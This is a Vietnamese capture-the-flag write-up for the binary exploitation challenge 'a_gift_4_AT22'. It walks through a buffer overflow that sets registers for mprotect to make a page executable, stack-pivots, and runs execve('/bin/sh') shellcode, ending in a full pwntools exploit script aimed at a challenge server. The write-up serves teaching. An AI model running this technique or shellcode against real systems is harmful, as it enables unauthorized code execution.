# a_gift_4_AT22---Write-up-----KCSC Recruitment 2027
Hướng dẫn cách giải bài a_gift_4_AT22 cho anh em mới chơi pwnable.

**Author:** Nguyễn Cao Nhân aka Nhân Sigma

**Category:** Binary Exploitation

**Date:** 21/12/2026

## 1. Mục tiêu

Đây là toàn bộ code bài này

<img width="706" height="547" alt="image" src="https://github.com/user-attachments/assets/5be72632-a7ee-4e4b-a695-326a5659b357" />

Ta có lỗi **BOF**, `buf` chỉ có `52` mà cho ghi tận 0x200, bên cạnh đó thì cuối bài gọi `syscall` với thanh ghi ta tùy ý chỉnh. Các thanh ghi nằm lần lượt ở : `rdi` ở `rbp-0x13`, `rsi` ở `rbp-0x37`, `rdx` ở `rbp-0x83` và `rax` ở `rbp-0xcc`. Nhưng nó cấm xài `execve`, còn lại thì cho hết. Giờ ý tưởng của mình là tìm kiếm 1 vùng nào đó ghi vào và thực thi shellcode. Nhưng mình không thể leak Stack nên mình nhìn sang vùng **Binary**

<img width="865" height="175" alt="image" src="https://github.com/user-attachments/assets/01cad54f-b2e6-42ea-8bc4-3aa78f40f981" />

**Binary** có 1 vùng màu chỉ cho `rp`, vậy là hết cách rồi à. Thực ra nhớ cái `syscall` mà mình tùy ý set không. Mình sẽ tạo ra 1 vùng `rwxp` cho thằng `0x400000`, sau đó ghi vào đó và thực thi shellcode.

Để setup `int mprotect(void *addr, size_t len, int prot);` thì ta cần setup các thanh ghi như sau

```Assembly
mov rax, 10          ; SYS_mprotect
mov rdi, 0x404000    ; Địa chỉ trang nhớ đã căn chỉnh
mov rsi, 0x1000      ; 4096 bytes
mov rdx, 7           ; PROT_READ | PROT_WRITE | PROT_EXEC
syscall
```

Sau khi set xong thì mình sẽ gọi lại thằng `main()` với `rbp` đã được sửa để ghi vào đây, sau đó sử dụng **Stack Pivot** là xong.

## 2. Cách thực thi

Đầu tiên là tạo 1 payload với các vị trí thanh ghi được setup sẵn

```Python
payload = b'\x00' * 0x34
payload += p16(10)
payload = payload.ljust(0x7d, b'\x00')
payload += p64(7)
payload = payload.ljust(0xc9, b'\x00')
payload += p64(0x1000)
payload = payload.ljust(0xed, b'\x00')
payload += p64(0x400000)
payload = payload.ljust(0x100, b'\x00')
payload += p64(0x4002c0)
payload += p64(0x40100B)
```

<img width="632" height="105" alt="image" src="https://github.com/user-attachments/assets/8522e84e-fcc8-417a-bd9c-d61783252904" />

<img width="895" height="175" alt="image" src="https://github.com/user-attachments/assets/07f35a8d-a993-42c6-b242-10902592f092" />

Đổi trắng thay đỏ, giờ thì mình sẽ thay `rbp` thành 1 vị trí bất kì trong đó và gọi thằng `read()` của main. Tiếp theo là ghi 1 chuỗi payload thực thi `execve(/bin/sh)` là xong

```Python
p.sendline(payload)

shellcode = """
    xor rsi, rsi
    xor rdx, rdx

    mov rbx, 0x68732f2f6e69622f
    push 0
    push rbx
    mov rdi, rsp

    xor eax, eax
    mov al, 59
    syscall
"""

sc = asm(shellcode)

payload = p64(0x4001c8)
payload += sc
payload = payload.ljust(0x100, b'\x00')
payload += p64(0x4001b8)
payload += p64(0x40104c)

p.send(payload)
```

Ta sẽ sửa `rbp` thành đầu payload và ở ngay đầu payload phải là địa chỉ trỏ vào shellcode thì nó mới thực thi được.

<img width="1228" height="581" alt="image" src="https://github.com/user-attachments/assets/d39d30be-ae3d-489f-a8ef-a123fa0faa48" />

Vậy là xong. Bài này siêu khó, bài này xứng đáng medium mà để easy đúng là đổi trắng thay đen như cách làm của bài 🐧.

## 3. Exploit

```Python
from pwn import *

context.arch = 'amd64'

p = process('./gift')
# p = remote('62.171.183.36', 33856)

payload = b'\x00' * 0x34
payload += p16(10)
payload = payload.ljust(0x7d, b'\x00')
payload += p64(7)
payload = payload.ljust(0xc9, b'\x00')
payload += p64(0x1000)
payload = payload.ljust(0xed, b'\x00')
payload += p64(0x400000)
payload = payload.ljust(0x100, b'\x00')
payload += p64(0x4002c0)
payload += p64(0x40100B)

p.sendline(payload)

shellcode = """
    xor rsi, rsi
    xor rdx, rdx

    mov rbx, 0x68732f2f6e69622f
    push 0
    push rbx
    mov rdi, rsp

    xor eax, eax
    mov al, 59
    syscall
"""

sc = asm(shellcode)

payload = p64(0x4001c8)
payload += sc
payload = payload.ljust(0x100, b'\x00')
payload += p64(0x4001b8)
payload += p64(0x40104c)

p.send(payload)

p.interactive()
```
